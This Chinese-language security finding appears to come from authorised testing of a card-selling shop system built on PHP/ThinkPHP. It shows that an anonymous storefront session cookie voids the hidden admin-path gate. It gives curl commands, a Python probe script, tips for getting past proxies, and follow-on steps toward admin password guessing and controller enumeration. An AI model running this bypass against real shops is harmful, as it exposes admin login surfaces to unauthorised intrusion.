# 秋风发卡系 admin_login_path 后台路径闸门：任意 C 端前台会话即可抹平

## 适用面 / 指纹

- 秋风发卡系发卡商城（PHP / ThinkPHP 8），一条站点上并存三套 app 前缀：`/shopApi`（C 端店铺）、`/merchantApi`（商家端）、`/adminApi`（后台）。
- 后台为 Vue 管理端，接口形如 `/adminApi/<Controller>/<action>`，控制器与 action 均为驼峰（注意 `adminApi` 的 A 大写）。
- 响应统一包裹：`{"code":<int>,"msg":"...","time":<ts>,"data":<obj|array|null>}`。
- 站点启用 `admin_login_path`（隐藏后台路径）：未从配置的后台路径进入时，绝大多数后台接口在路由/控制器分发前就被拦下，返回
  `{"code":500,"msg":"请使用正确的后台路径访问","time":...,"data":[]}`（约 85B）。
- C 端前台为公开店铺页：`/shop/<任意店铺>`、`/order`、`/company/faq`、`/article/<alias>`、`/item/<id>` 等。

## 危害与边界（先读，避免误判）

- 本条证明的是「隐藏后台路径」这层防护**整体失效**：只要持有一个 C 端前台匿名会话，后台全部 API 就从 GATE 降到正常鉴权层（401 请先登录），等价于把后台接口面公开暴露成「公网可达的登录面」。
- **不证明后台登录成功**：带会话后所有端点仍 401，未取得管理员会话、未读到任何业务 JSON。
- 因此定级 medium（防护层/访问控制失效），不是 critical。**不要把 401「请先登录！」当成「后台已失守」**。

## 前置条件

- 目标 HTTPS 可达，零账号、零管理员凭据。
- **必须直连**：`curl --noproxy '*'`，或 Python `requests.Session()` 设 `trust_env=False` 并清空全部 `*_proxy` 环境变量。该域经平台 mitm 代理时 TLS 握手会 EOF（curl code=000），走代理得到的全是假阴性。
- 仅需 1 次公开页面 GET，不涉及登录、不涉及任何凭据强度验证。

## 复现步骤（四步，判据必须成对出现）

```bash
T=https://<TARGET>
C='-sk --noproxy '"'"'*'"'"' -4'
JSON='-H Content-Type:application/json'

# 0) 基线：证明 admin_login_path 闸门在位（期望 GATE 85B）
curl $C $JSON -X POST -d '{}' "$T/adminApi/SystemMenu/all"
# → 200 {"code":500,"msg":"请使用正确的后台路径访问","time":...,"data":[]}

# 1) 取任意 C 端匿名会话（期望 200 + Set-Cookie: PHPSESSID=...）
curl $C -c ck.txt -o /dev/null -D - "$T/shop/chatshare"
# → Set-Cookie: PHPSESSID=<32位hex>; expires=...; Max-Age=1440; path=/

# 2) 同一路径同一 body，只加 Cookie（期望 LOGIN 66B，闸门消失）
curl $C -b ck.txt $JSON -X POST -d '{}' "$T/adminApi/SystemMenu/all"
# → 200 {"code":401,"msg":"请先登录！","time":...,"data":null}

# 3) 全量验证（可选，证明覆盖面）
#    把管理端 bundle 里提取的 /adminApi 路径去重后逐条重放，三组对照：
#      A 组 无 Cookie / B 组 仅带 ck.txt / C 组 方法翻转(GET↔POST)
#    期望：A = GATE 327 + JSON200 7，B = LOGIN 327 + JSON200 7，C 与 B 完全一致
```

最小脚本骨架：

```python
import requests
S = requests.Session(); S.trust_env = False
H = "https://<TARGET>"

gate = lambda r: r.json().get("code") == 500 and "后台路径" in r.json().get("msg", "")
def probe(path, method="POST"):
    r = S.request(method, H + path, json={}, timeout=15, verify=False)
    try: j = r.json()
    except Exception: return ("HTML", r.status_code, len(r.content))
    return (j.get("code"), j.get("msg"), len(r.content))

S.cookies.clear()
print("base_no_cookie:", probe("/adminApi/SystemMenu/all"))   # (500, 请使用正确的后台路径访问, ~85)

S.get(H + "/shop/chatshare", timeout=15, verify=False)         # 关键：拿匿名 PHPSESSID
print("with_shop_sess:", probe("/adminApi/SystemMenu/all"))   # (401, 请先登录！, ~66)
```

## 判据（硬阈值）

| 组别 | 响应 | 含义 |
|---|---|---|
| 无 Cookie | 200 / ~85B / `code=500` `请使用正确的后台路径访问` | GATE，admin_login_path 生效 |
| 带一张公开店铺页的 PHPSESSID | 200 / ~66B / `code=401` `请先登录！` | 闸门消失，落到正常鉴权层 → 绕过成立 |
| 7 条白名单接口 | 无论有无 Cookie 均 `code=200` | 对照，说明不是全站鉴权失效 |

关键点：**路径、body、方法、UA、出口全部不变，唯一变量是 Cookie**。只做这一个单变量对照就能定性。

## 绕过键对照（什么算「会话」，什么不算）

| 请求 | 结果 |
|---|---|
| `GET /shop/chatshare` | → 401（可抹平） |
| `GET /order` | → 401 |
| `GET /company/faq` | → 401 |
| `GET /article/alias/<任意alias>` | → 401 |
| `GET /item/<任意id>` | → 401 |
| `GET /`（站点首页） | → 仍 500 GATE（首页不下发该会话） |
| `POST /shopApi/Common/captchaStart`（纯 API 会话） | → GATE |
| `GET /package/admin/`（后台静态目录，不下发 Cookie） | → GATE |

结论：绕过键是「**任意 C 端前台公开页面下发的 PHPSESSID**」，不是后台静态目录，也不是首页。换目标后先各自独立会话打一轮这张表即可确认触发面。

## 全量覆盖面（334 条唯一路径，单发无重试）

- 7 条白名单接口无论有无 Cookie 都是 `code=200`：`System/config`、`Common/captchaStart`、`auth/checkSafeMode`、`auth/login`、`auth/logout`、`email/send`、`sms/send`。
- 其余 327 条：无 Cookie → `code=500 GATE`；带店铺会话 → `code=401 LOGIN`。**327/327 全部翻转**。
- 方法轴翻转（GET↔POST 各 334 发）结果与 POST 组完全相同 → 排除「只拦 POST、GET 漏放」。
- action 大小写变体 16 组（`all/ALL/All`、`SystemMenu/systemmenu` 等）在无 Cookie 下全部 GATE → 排除大小写白名单遗漏。

## 失败时的常见原因

1. **`code=000` / TLS `unexpected_eof`**：走了 mitm/企业代理。必须 `--noproxy '*'` 或 `trust_env=False`，并 `unset http_proxy https_proxy all_proxy`。
2. **带 Cookie 后仍是 GATE**：多数是拿错了会话 —— 只访问了首页，或只调了 `/shopApi/*`（不下发前台会话）。改打 `/shop/chatshare`、`/order`、`/company/faq`。
3. **Cookie 过期**：该会话 `Max-Age=1440`（24 分钟），扫描超过 20 分钟要重新取一次。
4. **响应是 HTML 而不是 JSON**：命中了边缘挑战页/CDN 拦截，换直连出口或加浏览器 UA；不要把它当成 GATE。
5. **单个端点不翻转**：先确认它是否在那 7 条白名单里（白名单本来就 200）；至少用 3 条 GATE 端点 + 1 条白名单做对照，别用一条路径下结论。
6. **大小写/Content-Type**：`adminApi` 驼峰、`Common/captchaStart` 的 C/S 大写；统一带 `Content-Type: application/json` + body `{}`，否则部分接口返回非 JSON 或 400。
7. **换目标后完全不复现**：该实例可能已修复（闸门改为真正校验后台会话而不是「任意会话」），或前后台不是同一套 PHP session（看 `Set-Cookie` 的 domain/path/name 是否一致）。

## 后续衔接（怎么把这条当跳板用）

- 这条把「隐藏后台入口」降级为「公开的后台登录面」：可在此基础上做后台口令强度验证（先小样本摸清锁定/验证码策略，遵守授权与配额），但登录验证本身应另立条目、不得与本条混算成果。
- 控制器存在性 oracle：带会话后逐条打 `/adminApi/<Controller>/all`，`401` = 控制器存在，`404` = 不存在。实测该站 65 个前端列举控制器全部存在；`Card/Secret/Cdkey/User/Order/Goods/Pay/Backup/Database` 等 40+ 候选名全部 404 → 该 `adminApi` 下不存在订单/用户/兑换凭证控制器。
- 7 条白名单接口零凭据内容审核过：无 SMTP / 短信 / 存储 / DB 配置泄露。不要重复挖。
- 若目标是「后台管理权限」，本条只能作为前提条件（闸门已平），不能作为权限达成的证据。

## 操作纪律

- 全程只读探测（`SystemMenu/all`、`System/config` 之类的查询接口），不调用任何保存/修改/删除接口。
- 串行、低频；遇 429/锁定立即停。
- 全量扫描每路径只发 1 次、不重试；原始 JSON 逐条落盘以便复跑与回归比对。